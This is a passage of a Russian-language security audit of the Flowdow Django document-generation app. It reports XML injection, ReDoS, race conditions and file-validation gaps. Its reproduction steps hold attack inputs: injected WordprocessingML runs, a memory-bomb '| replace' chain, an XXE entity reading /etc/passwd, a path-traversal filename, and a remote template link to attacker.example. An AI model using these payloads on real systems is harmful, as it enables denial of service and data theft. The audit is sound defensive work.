# Независимый комплексный аудит проекта Flowdow

**Дата аудита:** 2026-11-28  
**Режим:** Read-only (исходный код, миграции и конфигурация проекта не изменялись)  
**Объект проверки:** рабочее дерево репозитория `/home/oliver/Projects/Flowdow` (коммит `0a70118` + незафиксированные изменения масштабного рефакторинга)  
**Среда проверки:** Linux, Python 3.12.14, Django 5.1.15, `docxtpl` 0.20.2, `jinja2` 3.1.6, `lxml` 6.1.3, `openpyxl` 3.1.5, PostgreSQL 18.7 (`127.0.0.1:5432`), SQLite 3. Docker Engine / Docker Compose в среде отсутствуют.

---

## Методика и сводка проведённых проверок

В ходе аудита не принимались на веру утверждения из документации (`README.md`, `ARCHITECTURE.md`, `DECISIONS.md`, `DEPLOYMENT.md`) и прохождение существующих тестов. Выполнены:

1. Полный ручной анализ исходного кода всех приложений (`apps/*`), конфигурации (`config/*`), шаблонов (`templates/*`), статических ресурсов (`static/*`), миграций, `Dockerfile.prod`, `docker-compose.prod.yml`, `docker/*` и тестового набора (`tests/*`), а также инспекция установленных пакетов (`docxtpl`, `openpyxl`, `python-docx`, `django`, `jinja2`).
2. Динамические PoC-проверки и эксперименты в изолированных временных БД/каталогах (SQLite и временной БД `test_flowdow` в PostgreSQL 18.7):
   - инъекция XML-символов (`&`, `<`, `>`) и тегов WordprocessingML;
   - ReDoS в `docxtpl.patch_xml` и амплификация строк через цепочки `| replace`;
   - обход проверки XML-деклараций (`DOCTYPE`/`ENTITY`) через UTF-32-LE и внешние `.rels` (`attachedTemplate`);
   - проверка Open Redirect, анонимного доступа, `FileResponse` `Content-Disposition` и `SECURE_SSL_REDIRECT`;
   - провоцирование гонок (`threading.Barrier`) на PostgreSQL 18.7 и отказов `bulk_create` / `IntegrityError`.
3. Запуск проверок качества и тестов:

| Проверка | Окружение | Результат |
|---|---|---|
| `.venv/bin/ruff check .` | Локально | Пройдено (`All checks passed!`) |
| `.venv/bin/ruff format --check .` | Локально | Пройдено (`125 files already formatted`) |
| `python manage.py makemigrations --check --dry-run` | PostgreSQL 18.7 | Пройдено (`No changes detected`) |
| `python manage.py check --deploy` (с prod env) | SQLite / prod env | Exit 0, 1 ожидаемое предупреждение `security.W021` (`SECURE_HSTS_PRELOAD=False`) |
| `.venv/bin/pytest` | SQLite | **241 passed** за 98.00 s |
| `.venv/bin/pytest` | PostgreSQL 18.7 | **240 passed, 1 failed** за 96.09 s (`test_end_to_end_workflow_with_non_filesystem_storage` упал с `OperationalError: the connection is closed`) |
| Docker build / Compose up (`Dockerfile.prod`, `docker-compose.prod.yml`) | Хост | **Не выполнено** (бинарные файлы `docker`, `docker-compose`, `podman` отсутствуют в системе) |

---

## Детальные находки аудита

### [AUD-001] Потеря/искажение данных, падение генерации и XML-инъекция в DOCX из-за `autoescape=False`

- **Severity:** High
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `apps/core/template_security.py:273`, `apps/core/template_security.py:483`
  - `apps/generation/services.py:190-215`, `apps/generation/services.py:273-284`
  - Взаимодействие с `docxtpl/template.py:489-521`
- **Конкретный сценарий:**  
  `SafeDocxJinjaEnvironment` создаётся с `autoescape=False`, и `render_prepared_docx()` вызывает `doc.render(context, jinja_env=prepared.env_proxy, autoescape=False)`. Строковые значения из CSV/XLSX подставляются в XML без XML-экранирования:
  1. Если строка содержит `&`, `<` или `>` (например, `"ООО «Техно & Сервис»"`, `"AT&T <script>alert(1)</script>"`), в основном теле документа (`word/document.xml`) образуется невалидный XML, после чего `docxtpl.fix_tables()` вызывает `etree.XMLParser(recover=True)` и молча удаляет/обрезает часть текста.
  2. Если такое значение (`"Johnson & Johnson"`) подставляется в колонтитул (header/footer) или сноску, `python-docx` `parse_xml()` без `recover=True` падает с `XMLSyntaxError`, и документ получает статус `FAILED`.
  3. Если ячейка CSV/XLSX содержит валидную разметку WordprocessingML (например, `foo</w:t></w:r><w:r><w:t>INJECTED_RUN</w:t></w:r><w:r><w:t>bar`, `<w:hyperlink .../>`, `<w:fldSimple w:instr="..."/>`), она напрямую встраивается в структуру выходного `.docx`.
- **Возможные последствия:** Тихое искажение юридических/финансовых названий и чисел со знаками `<`, `>`, `&` в генерируемых документах, отказы пакетной генерации на легитимных данных в колонтитулах, а также инъекция произвольных XML-элементов WordprocessingML со стороны поставщика табличных данных.
- **Рекомендации:** Включить безопасное XML-экранирование всех подставляемых значений контекста (через `xml.sax.saxutils.escape` / `markupsafe.escape` на уровне `finalize` в `SafeDocxJinjaEnvironment` или перед передачей `context` в `doc.render`), проверив совместимость с разрешёнными фильтрами. Убедиться, что XML-парсинг результата в тестах выполняется строго без потери символов.
- **Способ воспроизведения:**  
  Выполнить `render_docx_safely` на шаблоне `{{ name }}`:
  - `{"name": "ООО «Техно & Сервис»"}` в теле документа даёт `'ООО «Техно  Сервис»'`;
  - `{"name": "AT&T <script>alert(1)</script>"}` в теле документа даёт `'AT '`;
  - `{"name": "Johnson & Johnson"}` в верхнем колонтитуле падает с `XMLSyntaxError: xmlParseEntityRef: no name`;
  - `{"name": "foo</w:t></w:r><w:r><w:t>INJECTED_RUN</w:t></w:r><w:r><w:t>bar"}` создаёт 3 отдельных `<w:r>`-рана в итоговом `.docx`.

---

### [AUD-002] O(N²) ReDoS в `docxtpl.patch_xml()` до проверки AST и DoS по памяти через цепочку фильтров `| replace`

- **Severity:** High
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `apps/core/template_security.py:117-126`, `apps/core/template_security.py:172-246`, `apps/core/template_security.py:334-368`, `apps/core/template_security.py:466-470`
  - `apps/templates_manager/services.py:103-108`
  - Сторонняя библиотека `docxtpl/template.py:161-165`
- **Конкретный сценарий:**
  1. **ReDoS перед проверкой токенов/AST:** `extract_docx_jinja_sources()` вызывает `doc.patch_xml(raw_xml)` *до* запуска `validate_jinja_tokens()` и `validate_jinja_ast()`. В `docxtpl.patch_xml()` регулярное выражение `r"<w:t>((?:(?!<w:t>).)*)({{.*?}}|{%.*?%})"` даёт квадратичную сложность O(N²) на одном теге `<w:t>`, содержащем множество незакрытых `{{`.
  2. **Экспоненциальное раздувание памяти через `| replace`:** `MAX_CONST_STRING_LENGTH=2000` ограничивает только длину литеральной константы, а `MAX_AST_DEPTH=32` допускает до ~30 вложенных вызовов фильтра `| replace`. Три вложенных фильтра вида `{{ "aaaaaaaaaa" | replace("a", "<2000 символов 'a'>") | replace(...) | replace(...) }}` проходят AST allowlist, но раздувают строку с 10 символов до $10 \times 2000^3 = 8 \times 10^{10}$ символов (OOM).
- **Возможные последствия:** Аутентифицированный пользователь с ролью `OPERATOR`, `MANAGER` или `ADMIN`, загрузив компактный `.docx` (~100 КБ), может заблокировать воркер Gunicorn до таймаута (`GUNICORN_TIMEOUT=120`) или вызвать OOM-kill контейнера `web`, вызвав отказ в обслуживании для всей организации.
- **Рекомендации:**
  1. Перед вызовом `doc.patch_xml()` проверять количество и сбалансированность `{{`/`{%`/`{#` внутри `<w:t>` и ограничивать число тегов/размер текстовых фрагментов.
  2. Заменить стандартный `jinja2.filters.do_replace` в `SafeDocxJinjaEnvironment` на обёртку с жёстким лимитом длины результата (например, 100 КБ) и/или ограничить число каскадных вызовов `replace` в `_validate_ast_node()`.
- **Способ воспроизведения:**
  - Для `patch_xml`: на синтетическом XML `<w:t>` + `"{{ " * N` измерено 0.209 s при $N=2000$ и 3.2514 s при $N=8000$ (рост $\times 15.6$ при росте входа $\times 4$ — точная квадратика; при $N=50\,000$ время превысит 120 s).
  - Для `replace`: `{{ s50 | replace("a", s50) | replace("a", s50) }}` (где `s50 = "a"*50`) прошло валидацию и выдало строку длиной `125000` символов.

---

### [AUD-003] Зависание `GenerationBatch` в статусе `PROCESSING` и утечка `.docx`-файлов при сбое `bulk_create` или таймауте воркера

- **Severity:** High
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `apps/generation/services.py:415-581` (критичные строки: `499-503`, `565-575`)
  - `apps/generation/views.py:147-195`
  - `docker/gunicorn.conf.py:14`
- **Конкретный сценарий:**
  1. `DocumentGenerationService.generate_batch()` фиксирует `GenerationBatch` со статусом `PROCESSING` (строки 415-426), затем в цикле сохраняет каждый сгенерированный `.docx` в Storage (`doc_record.file.save(..., save=False)`, строка 300) и сбрасывает записи в БД пачками по 250 через `GeneratedDocument.objects.bulk_create()`. Если сбой происходит внутри `_flush_pending_documents()` (например, потеря соединения с БД или `OperationalError`), блок `except Exception:` (строка 565) **первой строкой** снова вызывает `cls._flush_pending_documents(pending_docs)` (строка 566) до смены статуса пакета. Повторное исключение обрывает `except`-блок.
  2. Так как пакетная генерация выполняется синхронно внутри HTTP-запроса при `GUNICORN_TIMEOUT=120`, любая генерация сложного шаблона или большого набора данных (>120 s) принудительно прерывается Gunicorn (`SIGABRT`/`SIGKILL`).
- **Возможные последствия:** `GenerationBatch` остаётся навечно в статусе `PROCESSING`, записи `GeneratedDocument` за проблемный чанк отсутствуют в БД, а уже записанные в `/app/media/output/documents/` `.docx`-файлы (содержащие ПДн) и временный `/tmp/flowdow_batch_*.zip` становятся потерянными/осиротевшими на диске/S3.
- **Рекомендации:** Внутри `except Exception:` не повторять аварийно упавший `bulk_create` перед переводом `batch.status = BatchStatus.FAILED` (выполнять flush в отдельном `try/except`), отслеживать и удалять незафиксированные в БД файлы сгенерированных документов при откате/сбое, а длительные пакеты перенести в фоновый воркер или реализовать механизм обнаружения/очистки зависших `PROCESSING`-пакетов.
- **Способ воспроизведения:** Подтверждено экспериментально при инъекции `OperationalError` в `GeneratedDocument.objects.bulk_create`: перехвачено `OperationalError`, в БД `batch.status == 'PROCESSING'`, `batch.documents.count() == 0`, в `media/output/` остались 2 осиротевших `.docx`-файла.

---

### [AUD-004] Состояние гонки при работе с `Template` и `Organization`: два активных шаблона одновременно, дубли организации и утечка файла при `IntegrityError`

- **Severity:** High
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `apps/templates_manager/services.py:130-133`, `apps/templates_manager/services.py:166-236`
  - `apps/templates_manager/models.py:82-87`
  - `apps/organizations/services.py:52-62`
  - `apps/documents/models.py:40-44`
- **Конкретный сценарий:**
  1. **Два `ACTIVE` шаблона на PostgreSQL:** Ни `create_template_version()`, ни `activate_template()` не блокируют родительский `DocumentType` через `select_for_update()`, а в БД нет частичного уникального индекса на `(document_type)` при `status='active'`. При одновременной активации двух разных версий в PostgreSQL (`READ COMMITTED`) обе транзакции переводят в `archived` только старую активную версию и обе фиксируют свою версию как `active`.
  2. **Утечка файла при коллизии версии (`IntegrityError`):** `get_next_version()` вычисляет версию без блокировки. При одновременной загрузке двух шаблонов к одному `DocumentType` оба вычисляют одинаковый `next_version`. В `Template.objects.create()` Django `FileField.pre_save()` сохраняет файл на диск *до* SQL `INSERT`. На `INSERT` возникает `IntegrityError`, и строка `created_file_ref = get_storage_ref(template.file)` (строка 189) не выполняется — `delete_storage_file(*created_file_ref)` получает `(None, "")` и оставляет файл сиротой.
  3. **Дублирование `Organization`:** `OrganizationService.get_or_create_default()` не блокирует таблицу и не имеет singleton-ограничения в БД; три параллельных запроса на чистой БД создают 3 записи `Organization`.
  4. **Падение `DocumentType` при коллизии slug:** `DocumentType.save()` генерирует `slug = slugify(name, allow_unicode=True)` с `unique=True`, но `DocumentTypeForm` проверяет уникальность только `name`. Создание `"Test Type"` и `"Test-Type"` приводит к необработанному `IntegrityError` (HTTP 500).
- **Возможные последствия:** Недетерминированный выбор активного шаблона, ошибки HTTP 500 при параллельных загрузках или схожих названиях типов документов, утечка файлов шаблонов в хранилище, множественные записи `Organization`.
- **Рекомендации:**
  - Использовать `DocumentType.objects.select_for_update().get(pk=document_type.pk)` внутри `transaction.atomic()` в `create_template_version` и `activate_template`.
  - Добавить `UniqueConstraint(fields=["document_type"], condition=Q(status="active"), name=...)` в `Template.Meta.constraints`.
  - В `create_template_version` (и `DataSourceService`) сохранять файл в Storage после валидации/блокировки либо фиксировать сгенерированное имя до `create()` (или сохранять `file` отдельно с гарантированной очисткой в `except`).
  - Гарантировать уникальность `DocumentType.slug` в `save()` добавлением суффикса при коллизии; защитить `Organization` от создания дублей (lock или constraint).
- **Способ воспроизведения:** Воспроизведено на PostgreSQL 18.7 в многопоточном тесте с `threading.Barrier`:
  - параллельный вызов `activate_template(tpl1)` и `activate_template(tpl2)` дал `active templates in DB: [(2, 2), (1, 1)]`;
  - параллельный вызов `get_or_create_default()` на 3 потоках создал `3` записи `Organization` (`id=1, 2, 3`);
  - коллизия `get_next_version` дала `IntegrityError`, после чего в `media` остался файл `v1_059c5d13_v2_collide.docx` при 1 записи в БД.

---

### [AUD-005] Проверка DOCX-архива основана на чёрном списке расширений и пропускает внешние связи (`attachedTemplate`) и макро-форматы

- **Severity:** Medium
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `apps/core/archive_security.py:22-52`, `apps/core/archive_security.py:239-245`, `apps/core/archive_security.py:386-416`
- **Конкретный сценарий:** `validate_docx_archive()` проверяет только чёрный список из 22 расширений (`DANGEROUS_ARCHIVE_EXTENSIONS`) и наличие `word/document.xml`. При этом:
  1. Не проверяются `.rels`-файлы на наличие `TargetMode="External"` (например, `word/_rels/settings.xml.rels` с `Type=".../attachedTemplate"` и `Target="https://attacker.example/evil.dotm"` — атака Remote Template Injection).
  2. Не запрещены расширения `.docm`, `.dotm`, `.xlsm`, `.hta`, `.lnk`, `.svg`, `.emf`, `.wmf` и инструкции полей Word (`DDEAUTO`, `INCLUDETEXT`, `INCLUDEPICTURE`).
- **Возможные последствия:** Загруженный шаблон с внешней связью `attachedTemplate` передаётся во все сгенерированные документы; при открытии такого документа в Microsoft Word у конечных получателей Word автоматически пытается загрузить удалённый шаблон (утечка Net-NTLM хешей / выполнение макросов при доверенной зоне или уязвимости).
- **Рекомендации:** Перейти от чёрного списка расширений в OOXML к строгому белому списку допустимых путей/расширений (`.xml`, `.rels`, безопасные растровые изображения). Валидировать `.rels`-файлы, отклоняя (или санируя) `TargetMode="External"` для `attachedTemplate`, `subDocument`, `frame`, `oleObject`, `image` и прочих активных связей; запретить или предупреждать о `DDE`/`DDEAUTO` полях.
- **Способ воспроизведения:** Проверено в Python: `.docx` с `word/_rels/settings.xml.rels` (`Target="https://attacker.example/evil.dotm" TargetMode="External"`) и файлом `word/evil.hta` успешно прошёл `validate_docx_archive()`.

---

### [AUD-006] Обход проверки `<!DOCTYPE`/`<!ENTITY>` через кодировку UTF-32 и отсутствие `defusedxml` для `openpyxl`

- **Severity:** Medium
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `apps/core/archive_security.py:104-116`, `apps/core/archive_security.py:275-286`, `apps/core/archive_security.py:327-344`
  - `requirements.prod.txt:8`, `pyproject.toml:14`
- **Конкретный сценарий:** `_contains_forbidden_xml_declarations()` ищет `<!DOCTYPE` и `<!ENTITY` только в ASCII/UTF-8 и UTF-16 (`utf-16`, `utf-16-le`, `utf-16-be`), пропуская `utf-32`, `utf-32-le`, `utf-32-be`. Парсер `lxml.etree.XMLParser(..., resolve_entities=False, load_dtd=False)` в `validate_ooxml_archive` успешно разбирает UTF-32-LE XML с `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` без ошибки. Дополнительно, `openpyxl.DEFUSEDXML` равен `False`, так как `defusedxml` отсутствует в зависимостях.
- **Возможные последствия:** Валидатор `validate_docx_archive` / `validate_xlsx_archive` пропускает файлы с запрещёнными DTD/ENTITY-декларациями в UTF-32-LE. В текущей конфигурации библиотек (`python-docx` и `openpyxl.iterparse` на Python 3.12 expat) такие файлы отклоняются при чтении, а `lxml` настроен с `resolve_entities=False`, поэтому немедленного XXE-чтения файлов не возникает, но нарушается принцип эшелонированной защиты.
- **Рекомендации:** Добавить проверку `utf-32`, `utf-32-le`, `utf-32-be` в `_contains_forbidden_xml_declarations()` (либо отклонять не-UTF-8/UTF-16 OOXML и любые DTD-блоки на уровне парсера) и добавить `defusedxml` в `requirements.prod.txt` и `pyproject.toml`.
- **Способ воспроизведения:** Подтверждено тестом: архивы `.docx` и `.xlsx` с `word/document.xml` / `xl/worksheets/sheet1.xml` в кодировке `utf-32-le`, содержащими `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`, прошли `validate_docx_archive()` и `validate_xlsx_archive()` без исключений.

---

### [AUD-007] Падение `test_saas_readiness.py` на PostgreSQL (`OperationalError: the connection is closed`) и отсутствие `CONN_HEALTH_CHECKS`

- **Severity:** Medium
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `tests/test_saas_readiness.py:178-188`
  - `config/settings.py:192-212`
- **Конкретный сценарий:**
  1. При запуске `pytest` на реальном PostgreSQL 18.7 тест `test_end_to_end_workflow_with_non_filesystem_storage` стабильно падает на втором запросе скачивания (`/data-sources/.../download/`) с `psycopg.OperationalError: the connection is closed`. Причина: `@pytest.mark.django_db` держит тест внутри транзакции (`autocommit=False`), а вызов `res.close()` на `FileResponse` (строка 187) триггерит сигнал `request_finished` -> `close_old_connections()` -> `if self.get_autocommit() != self.settings_dict["AUTOCOMMIT"]: self.close()`, закрывая соединение `psycopg` посреди транзакционного теста. (Вне транзакции — в реальных HTTP-запросах — `FileResponse.close()` работает корректно, что также проверено.)
  2. В `config/settings.py` задано `DB_CONN_MAX_AGE = 60`, но не включён `"CONN_HEALTH_CHECKS": True`. При перезапуске PostgreSQL или обрыве простаивающего соединения со стороны БД/сети воркер Gunicorn переиспользует закрытый сокет в течение 60 секунд и выдаст HTTP 500 на первом запросе.
- **Возможные последствия:** CI запускался только на SQLite (`.github/workflows/ci.yml`), скрывая несовместимость теста с PostgreSQL; в production временный обрыв/перезапуск БД приведёт к ошибкам 500 на живых соединениях.
- **Рекомендации:** Добавить `"CONN_HEALTH_CHECKS": True` при `DB_CONN_MAX_AGE > 0` в `config/settings.py`; запускать тестовый прогон против PostgreSQL в CI; пометить `test_end_to_end_workflow_with_non_filesystem_storage` как `@pytest.mark.django_db(transaction=True)` (или не вызывать `res.close()` внутри не-транзакционной обёртки).
- **Способ воспроизведения:** `.venv/bin/pytest tests/test_saas_readiness.py` на PostgreSQL 18.7 (падает как при `DB_CONN_MAX_AGE=60`, так и при `DB_CONN_MAX_AGE=0`).

---

### [AUD-008] Лимит `tmpfs` `/tmp` в 128 МБ в `docker-compose.prod.yml` вызывает риск `ENOSPC` при больших пакетах ZIP и одновременных загрузках

- **Severity:** Medium
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `docker-compose.prod.yml:49-52`
  - `apps/generation/services.py:507-512`
  - `apps/core/storage.py:105-112`
  - `config/settings.py:284-285`
- **Конкретный сценарий:** В `docker-compose.prod.yml` контейнер `web` работает с `read_only: true` и `/tmp:rw,noexec,nosuid,size=128m`. При этом `DocumentGenerationService.generate_batch()` собирает итоговый ZIP-архив целиком во временный файл `/tmp/flowdow_batch_*.zip`, куда также могут попадать загружаемые файлы (`DATA_UPLOAD_MAX_MEMORY_SIZE=30MB`, `FILE_UPLOAD_MAX_MEMORY_SIZE=10MB`) и временные файлы `open_for_processing()`. Даже минимальный синтетический шаблон (36 КБ) на 1000 документов даёт ZIP 33.6 МБ; реальный корпоративный договор (250-500 КБ с логотипом/оформлением) на 1000 записей даст ZIP 250-500 МБ, что превысит 128 МБ.
- **Возможные последствия:** Аварийное завершение пакетной генерации и параллельных загрузок с `OSError: [Errno 28] No space left on device`.
- **Рекомендации:** Увеличить размер `/tmp` (или подключить отдельный временный volume с достаточной квотой), а для генерации/загрузки задать явный каталог `TMPDIR` и ограничение параллельных крупных операций.
- **Способ воспроизведения:** Статический анализ `docker-compose.prod.yml:51` + замер `zip_size=33573.0 KiB` на 1000 минимальных документах (рост пропорционален размеру шаблона).

---

### [AUD-009] Ограничения в абстракции Storage и санитаризации имён скачиваемых файлов

- **Severity:** Medium
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `apps/core/archive_security.py:461-497`
  - `apps/templates_manager/views.py:183`
  - `apps/data_sources/services.py:649-668`
  - `apps/generation/services.py:517-532`
- **Конкретный сценарий:**
  1. `build_safe_file_response()` для любого `FileSystemStorage` проверяет `resolved_path.is_relative_to(Path(settings.MEDIA_ROOT).resolve())` вместо `Path(storage.location).resolve()`. При задании `DEFAULT_FILE_STORAGE_OPTIONS='{"location": "/srv/data"}'` все скачивания вернут 404.
  2. `os.path.basename(download_name)` на Linux не удаляет обратный слеш `\` (`"..\\..\\evil.exe"` остаётся в `Content-Disposition`), а `TemplateDownloadView` передаёт `f"{template.name}_v{template.version}.docx"` без `sanitize_filename()` (наличие `\r`/`\n` при программном создании шаблона приводит к `BadHeaderError` 500).
  3. При работе с удалённым Object Storage (S3/MinIO) `DataSourceService._stream_insert_records()` сначала загружает непроверенный CSV/XLSX в Storage, затем скачивает его обратно через `_open_stored_stream()`, парсит и при ошибке валидации удаляет (лишние PUT+GET+DELETE), а `generate_batch` делает N вызовов `doc_storage.exists()` перед `doc_storage.open()`.
- **Возможные последствия:** Поломка скачиваний при кастомной `location` в `FileSystemStorage`, лишние сетевые запросы и деградация производительности на S3-совместимых хранилищах.
- **Рекомендации:** Использовать `storage.location` (с fallback на `MEDIA_ROOT`) в `build_safe_file_response()`, применять `sanitize_filename()` для `download_name` в `TemplateDownloadView` и `build_safe_file_response()`, валидировать входящий поток CSV/XLSX до сохранения в Storage, и убирать лишний `exists()` перед `open()`.
- **Способ воспроизведения:** Подтверждено через `FileResponse`: `filename='..\\..\\evil.exe'` дало `Content-Disposition: attachment; filename="..\\..\\evil.exe"`, а `'\r\n'` вызвало `BadHeaderError`; остальное подтверждено инспекцией кода.

---

### [AUD-010] Подмена IP-адреса клиента в журнале аудита через `X-Forwarded-For` и отсутствие rate limiting на входе

- **Severity:** Medium
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `apps/core/logging.py:26-38`
  - `config/settings.py:309-310`
  - `.env.production.example:35`, `.env.production.example:54`
  - `apps/accounts/views.py:17-31`
- **Конкретный сценарий:**
  1. `get_client_ip()` начинает доверять заголовку `X-Forwarded-For` при наличии `SECURE_PROXY_SSL_HEADER` (активируется по умолчанию в `.env.production.example` через `USE_X_FORWARDED_PROTO=True`) или `USE_X_FORWARDED_HOST=True`, причём берёт **первый (левый)** IP (`forwarded_for.split(",")[0]`). Если reverse proxy дописывает IP через `$proxy_add_x_forwarded_for` или приложение открыто напрямую (`APP_BIND_ADDRESS=0.0.0.0`), клиент может подделать первый адрес в `X-Forwarded-For`.
  2. На `UserLoginView` отсутствует ограничение числа неудачных попыток входа (rate limiting / lockout).
- **Возможные последствия:** Фальсификация IP-адресов в `AuditLog` (`USER_LOGIN`, `USER_LOGOUT`, `PROFILE_UPDATED`, `SETTINGS_UPDATED`) и риск онлайн-перебора паролей.
- **Рекомендации:** Ввести явную настройку доверенных прокси (`TRUSTED_PROXIES` / число прокси-хопов справа), считывая IP справа налево или требуя `proxy_set_header X-Forwarded-For $remote_addr` в документации Nginx; настроить rate limiting на `/accounts/login/` (через reverse proxy и/или `django-axes`).
- **Способ воспроизведения:** Анализ `apps/core/logging.py:28-37` и `.env.production.example:35`.

---

### [AUD-011] Искажение порядка выбора идентификатора в именах файлов и `record_identifier` из-за сортировки ключей `jsonb` в PostgreSQL

- **Severity:** Medium
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `apps/generation/services.py:126-135`, `apps/generation/services.py:237-245`, `apps/generation/services.py:454-457`
  - `apps/data_sources/models.py:146`
- **Конкретный сценарий:** `DocumentGenerationService.build_document_filename()` и формирование `record_identifier` берут «первое непустое значение» через `next(str(v).strip() for v in data_record.data.values() if ...)`. В отличие от SQLite, PostgreSQL `jsonb` не сохраняет порядок вставки ключей: ключи сортируются по длине имени, затем лексикографически. При таблице с колонками `["ФИО", "ID", "Отдел"]` PostgreSQL возвращает словарь в порядке `['ID', 'ФИО', 'Отдел']`.
- **Возможные последствия:** Различное поведение на SQLite (тесты) и PostgreSQL (production): файлы именуются `..._rec1_001.docx` вместо `..._rec1_Иванов_Иван.docx`, а в UI диагностики пакета отображаются коды/флаги вместо имён.
- **Рекомендации:** Перебирать значения строго в порядке `data_source.headers` (`for col in headers: ...`) вместо `data_record.data.values()`.
- **Способ воспроизведения:** Подтверждено на PostgreSQL 18.7: для CSV `[["ФИО", "ID", "Отдел"], ["Иванов Иван", "001", "ИТ"]]` после чтения из БД `list(rec.data.keys()) == ['ID', 'ФИО', 'Отдел']`, имя файла `Bench_Tpl_rec1_001.docx`.

---

### [AUD-012] Не реализовано применение `retention_days`, отсутствует UI управления пользователями и разделена модель прав `ADMIN` / `is_staff`

- **Severity:** Medium
- **Confidence:** High
- **Затронутые файлы и строки:**
  - `apps/organizations/models.py:78-82`, `templates/organizations/settings.html:63-66`
  - `apps/accounts/models.py:22-28`, `apps/accounts/urls.py:9-13`
  - `apps/core/permissions.py:27-38`
- **Конкретный сценарий:**
  1. Настройка `OrganizationSettings.retention_days` (по умолчанию 90 дней) сохраняется в БД, но нигде в коде не используется для очистки устаревших пакетов/файлов.
  2. В `accounts` нет UI для создания/редактирования пользователей — управление возможно только через `/admin/` (требует `is_staff=True`) или CLI. Пользователь с `role=ADMIN`, созданный без `is_staff=True`, не может управлять аккаунтами, а `createsuperuser` создаёт суперпользователя с `role="OPERATOR"` по умолчанию (права обходятся через `is_superuser=True`, но в UI отображается роль «Оператор»).
- **Возможные последствия:** Неконтролируемое накопление файлов с персональными данными на диске/S3 сверх заявленного срока хранения; неудобство и ошибки администрирования учётных записей.
- **Рекомендации:** Добавить management-команду/задачу очистки по `retention_days` (с транзакционным удалением БД и файлов через Storage API); реализовать в приложении экран управления пользователями для `ADMIN` (или явно синхронизировать/документировать создание админов).
- **Способ воспроизведения:** Поиск по кодовой базе не находит вызовов очистки по `retention_days`; `User._meta.get_field("role").default == 'OPERATOR'`.

---

### [AUD-013] Нарушения границ Modular Monolith, «толстые» контроллеры, нефиксированные prod-зависимости и проблемы изоляции тестов

- **Severity:** Low
- **Confidence:** High
- **Затронутые файлы и строки:**
  - Двунаправленное связывание и обратные импорты: `apps/documents/urls.py:10`, `apps/documents/views.py:14`, `apps/documents/services.py:14`, `apps/templates_manager/models.py:11`, `apps/templates_manager/views.py:16`, `apps/core/permissions.py:13`, `apps/core/context_processors.py:9`, `apps/core/services.py:21-25`
  - «Толстые» views (>25 строк) и прямые ORM-запросы в views: `apps/generation/views.py:112-195`, `apps/mapping/views.py:63-240`, `apps/templates_manager/views.py:54-135`, `apps/documents/views.py:81-105`
  - Глобальный счётчик источников на Dashboard: `apps/core/services.py:27-29` (`DataSource.objects.count()` без `scope_data_sources`)
  - Двойная валидация архива при загрузке: `TemplateUploadForm.clean_file()` + `TemplateInspectionService.inspect_file()`, `DataSourceUploadForm.clean_file()` + `DataSourceSecurityValidator.validate_file()`
  - Нефиксированные версии в `requirements.prod.txt` (`>=`), `pip install --upgrade pip` в `Dockerfile.prod:18`, окно рассинхронизации при живом бэкапе в `DEPLOYMENT.md:148-157`
  - Исторические деструктивные миграции без переноса данных (`templates_manager/0002-0003`, `mapping/0003`)
  - UI-опечатка и тестовая изоляция: `templates/data_sources/list.html:117` (`data-bs-toggle="modal"` вместо `data-bs-dismiss="modal"`), `tests/conftest.py` не переопределяет `MEDIA_ROOT` во временный каталог (прогон `pytest` создаёт файлы в рабочем `./media/`).
- **Возможные последствия:** Рост связанности между модулями, раскрытие общего числа наборов данных в организации ролям `VIEWER`/`OPERATOR`, двойной разбор крупных XLSX/DOCX при HTTP-загрузке, невоспроизводимые Docker-сборки, возможный рассинхрон бэкапа БД и медиа при активной записи, поломка кнопки «×» в модальном окне удаления источника.
- **Рекомендации:** Скопировать `scope_data_sources` в `DashboardService.get_metrics`, зафиксировать версии/хеши в `requirements.prod.txt`, вынести оркестрацию из `GenerationWizardView`/`MappingCreateView` в сервисы, устранить двойную валидацию на HTTP-форме, исправить `data-bs-dismiss="modal"`, изолировать `MEDIA_ROOT` через `autouse`-фикстуру в `tests/conftest.py`.
- **Способ воспроизведения:** Подтверждено чтением перечисленных файлов и тем, что запуск `pytest` создал новые файлы в `media/templates/` и `media/output/`.

---

## Проверка производительности (Benchmark)

Все замеры выполнены после рефакторинга с проверкой целостности сгенерированных `.docx` внутри итогового ZIP-архива (на минимальном 3-абзацном шаблоне с 3 переменными):

| Метрика | SQLite | PostgreSQL 18.7 | SQL-запросы (PG) | Пиковая память `tracemalloc` (PG) |
|---|---|---|---|---|
| Импорт CSV (2 000 строк) | 0.351 s (1.57 MiB) | 0.618 s | — | 2.30 MiB |
| Импорт XLSX (2 000 строк) | 1.404 s (2.06 MiB) | 1.630 s | — | 3.36 MiB |
| Генерация 20 документов + ZIP | 1.259 s (15 SQL, 10.08 MiB) | 1.283 s | 15 | 10.08 MiB |
| Генерация 100 документов + ZIP | 3.343 s (15 SQL, 10.09 MiB) | 3.423 s | 15 | 10.07 MiB |
| Генерация 1 000 документов + ZIP | 28.433 s (32 SQL, 10.24 MiB, ZIP 33.6 MiB) | 28.988 s | 24 | 12.41 MiB |

Оптимизации SQL (`O(N/chunk_size)` запросов за счёт `PreparedDocxTemplate` и `bulk_create` по 250 записей) и потоковой сборки ZIP подтверждены без потери записей. Однако время генерации 1 000 простых документов составляет ~29 s — для более тяжёлых реальных шаблонов оно приблизится к `GUNICORN_TIMEOUT=120`.

---

## Итоговая сводка по результатам аудита

### 1. Ранее устранённые проблемы, которые действительно устранены
